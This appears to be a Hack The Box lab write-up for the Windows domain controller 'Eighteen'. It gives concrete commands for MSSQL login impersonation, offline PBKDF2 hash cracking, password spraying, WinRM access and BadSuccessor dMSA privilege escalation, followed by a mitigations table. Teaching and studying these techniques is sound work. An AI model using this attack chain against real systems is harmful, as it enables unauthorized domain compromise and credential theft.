# HTB — Eighteen

| **Operating System** | **Difficulty** | **Role** | **Platform** |
|---|---|---|---|
| Windows | Easy | Active Directory Domain Controller | Hack The Box |

**Skills demonstrated:** MSSQL enumeration and login impersonation, offline PBKDF2 cracking, password spraying, and Active Directory privilege escalation through delegated Managed Service Account (dMSA) abuse (BadSuccessor, CVE-2025-53779).

---

## Table of Contents

- [Overview](#overview)
- [Attack Chain](#attack-chain)
- [Tools](#tools)
- [1. MSSQL Access](#1-mssql-access)
- [2. Login Impersonation and Hash Extraction](#2-login-impersonation-and-hash-extraction)
- [3. Offline Cracking](#3-offline-cracking)
- [4. Lateral Movement](#4-lateral-movement)
- [5. Domain Escalation — BadSuccessor and dMSA Abuse](#5-domain-escalation--badsuccessor-and-dmsa-abuse)
- [Root Cause and Mitigations](#root-cause-and-mitigations)
- [Key Lessons](#key-lessons)
- [References](#references)

---

## Overview

Starting from provided MSSQL credentials, a SQL login that lacks direct database access uses `EXECUTE AS LOGIN` to impersonate a higher-privileged login and read an application's users table.

That yields a Werkzeug PBKDF2-SHA256 password hash, which is cracked offline against `rockyou`. The recovered password is then sprayed across domain accounts and provides access over WinRM. From there, a `CreateChild` right on an organizational unit allows creation of a delegated Managed Service Account (dMSA) and abuse of the Windows Server 2025 dMSA migration flow (BadSuccessor) to obtain domain-admin-level privileges.

## Attack Chain

| Phase | Technique | Result |
|---|---|---|
| Initial access | MSSQL (1433) with provided credentials | SQL access as `kevin` |
| Database privilege escalation | `EXECUTE AS LOGIN = 'appdev'` | Read `financial_planner.dbo.users` and retrieve a PBKDF2 hash |
| Cracking | PBKDF2-HMAC-SHA256 | Recover the account password |
| Lateral movement | Password spray and WinRM | Access as `adam.scott` |
| Domain escalation | `CreateChild` on the Staff OU, dMSA creation, and BadSuccessor | Domain-admin-level access |

## Tools

| Tool | Purpose |
|---|---|
| `impacket-mssqlclient` | Connect to MSSQL and interact with SQL Server |
| `hashcat` | Offline PBKDF2-HMAC-SHA256 password cracking |
| `netexec` | Password spraying against domain accounts |
| `evil-winrm` | Remote PowerShell access over WinRM |
| PowerView | Active Directory ACL enumeration |
| dMSA / BadSuccessor exploitation tool | dMSA creation and BadSuccessor abuse (for example, SharpSuccessor or Python PoCs) |

---

## 1. MSSQL Access

`impacket-mssqlclient` takes a single `username:password@target` positional argument. A space before `@` breaks argument parsing, and the target must remain attached to the credential string.

```bash
impacket-mssqlclient kevin:'<PASSWORD>'@eighteen.htb -target-ip 10.10.11.252
```

## 2. Login Impersonation and Hash Extraction

The provided login cannot access the application database directly:

```text
ERROR(DC01): The server principal "kevin" is not able to access the database "financial_planner"
```

Check for impersonation rights, then assume a login that has access:

```sql
SELECT SUSER_NAME();

-- Logins this principal may impersonate
SELECT * FROM sys.fn_my_permissions(NULL, 'SERVER')
WHERE permission_name = 'IMPERSONATE';

EXECUTE AS LOGIN = 'appdev';
USE financial_planner;

SELECT TABLE_NAME FROM information_schema.tables WHERE TABLE_SCHEMA = 'dbo';
SELECT * FROM users;
```

The `users` table contained a Werkzeug-format hash for the `admin` user:

```text
pbkdf2:sha256:600000$<SALT>$<HASH>
```

The Werkzeug format is:

```text
pbkdf2:sha256:<iterations>$<salt>$<hex-digest>
```

The salt is a literal ASCII string, and the digest is hexadecimal.

## 3. Offline Cracking

**Parameters:** PBKDF2-HMAC-SHA256, 600,000 iterations, and a literal (not Base64-encoded) salt.

A short Python check confirms a candidate against the hexadecimal digest directly, using the literal salt:

```python
import hashlib
import binascii

salt = b'<SALT>'          # literal ASCII salt from the hash string
iterations = 600000
expected = '<HEX_DIGEST>'

for pwd in ["iloveyou", "iloveyou1", "admin123"]:
    dk = hashlib.pbkdf2_hmac('sha256', pwd.encode(), salt, iterations)
    if binascii.hexlify(dk).decode() == expected:
        print(f"[+] Password: {pwd}")
```

Hashcat mode `-m 10900` (PBKDF2-HMAC-SHA256) expects the format:

```text
sha256:<iterations>:<base64 salt>:<base64 digest>
```

Both the salt and the digest must be Base64-encoded. The literal salt must therefore be encoded first:

```bash
# Base64-encode the literal salt and the raw digest
python3 -c "import base64,binascii; \\
print('sha256:600000:' + base64.b64encode(b'<SALT>').decode() + ':' \\
+ base64.b64encode(binascii.unhexlify('<HEX_DIGEST>')).decode())" > hash.txt

hashcat -m 10900 hash.txt /usr/share/wordlists/rockyou.txt -O
```

Putting the literal salt into the Hashcat line without encoding it does not work: Hashcat Base64-decodes that field, so an unencoded salt is interpreted as different bytes and no candidate matches. The recovered password therefore comes from the correctly encoded line (or the Python check above), not from a line containing a raw salt.

## 4. Lateral Movement

Spray the recovered password across domain accounts, then log in over WinRM as the account that accepts it:

```bash
# Domain spray (omit --local-auth for domain accounts;
# --local-auth tests local SAM accounts only)
netexec smb 10.10.11.252 -u users.txt -p '<PASSWORD>' -d eighteen.htb

evil-winrm -i 10.10.11.252 -u adam.scott -p '<PASSWORD>'
type C:\Users\adam.scott\Desktop\user.txt
# HTB{REDACTED}
```

## 5. Domain Escalation — BadSuccessor and dMSA Abuse

Enumerate ACLs for a principal controlled by the current user:

```powershell
Import-Module .\PowerView.ps1
Find-InterestingDomainAcl -ResolveGUIDs |
  ? { $_.IdentityReferenceName -match 'adam.scott' }
# CreateChild on the Staff OU
```

A `CreateChild` right on an OU is enough to create a dMSA there and abuse the migration flow.

### BadSuccessor Overview

As of **2026-11-22**, according to Akamai and Microsoft, BadSuccessor (CVE-2025-53779) abuses delegated Managed Service Accounts, introduced in Windows Server 2025. When a controlled dMSA is linked to an existing account as its **predecessor**, the KDC treats the dMSA as that account's successor and issues it the predecessor's privileges.

Akamai reports that the attack works under the default configuration, and in a domain with at least one Windows Server 2025 domain controller even if dMSAs are not otherwise in use. Microsoft patched the vulnerability in August 2025.

### Escalation Flow

1. Create a dMSA under the Staff OU using the `CreateChild` right.
2. Set its predecessor link to a high-privileged account (for example, `Administrator`) and mark the migration state as completed.
3. Authenticate as the dMSA. The issued ticket carries the predecessor's privileges, giving domain-admin-level access.

Retrieve the root flag:

```powershell
type C:\Users\Administrator\Desktop\root.txt
# HTB{REDACTED}
```

> **Technique clarification before publication:** Confirm the exact technique used. The original notes label this step “dMSA / BadSuccessor” in one place and “RBCD (Resource-Based Constrained Delegation)” in another. These are distinct techniques: BadSuccessor abuses the dMSA `msDS-ManagedAccountPrecededByLink` migration path, while RBCD abuses `msDS-AllowedToActOnBehalfOfOtherIdentity`. The `CreateChild`-on-OU → dMSA-creation path described here is BadSuccessor. State whichever technique was actually used and remove the other label.

---

## Root Cause and Mitigations

| Layer | Issue | Recommended Fix |
|---|---|---|
| MSSQL | `IMPERSONATE` granted to a low-privileged login | Remove unnecessary `IMPERSONATE` grants and apply least privilege to SQL logins. |
| Application | Password hashes stored in an application database reachable through SQL | Isolate credential storage and restrict which SQL logins can read it. |
| Credentials | Weak password was crackable with `rockyou`, despite 600,000 PBKDF2 iterations | Enforce password length and complexity; iteration count does not protect a guessable password. |
| Active Directory | A non-admin principal held `CreateChild` on an OU | Audit and remove OU `CreateChild` / `GenericAll` grants from non-privileged principals. |
| Patching | Windows Server 2025 domain controller vulnerable to BadSuccessor | Apply the CVE-2025-53779 patch; review permissions on OUs, containers, and dMSA objects; monitor anomalous dMSA creation and changes to `msDS-ManagedAccountPrecededByLink`. |

## Key Lessons

- `EXECUTE AS LOGIN` can turn a weak SQL login into any login it is permitted to impersonate; impersonation rights are a privilege boundary.
- Match the hash format to the tool: Werkzeug stores a literal salt and hexadecimal digest, while Hashcat `-m 10900` expects Base64 for both the salt and the digest.
- Keep Active Directory escalation techniques named precisely. BadSuccessor and RBCD are different primitives with different fixes.

## References

- Akamai — *Abusing dMSA for Privilege Escalation (BadSuccessor)*, 2025-05-21
- Akamai — *Analyzing the BadSuccessor patch (CVE-2025-53779)*, 2025-08
- The Hacker News — Windows Server 2025 dMSA / BadSuccessor
- Impacket — `mssqlclient`
- Hashcat — Example hashes (mode 10900)

---

*Performed against a Hack The Box machine for educational purposes.*
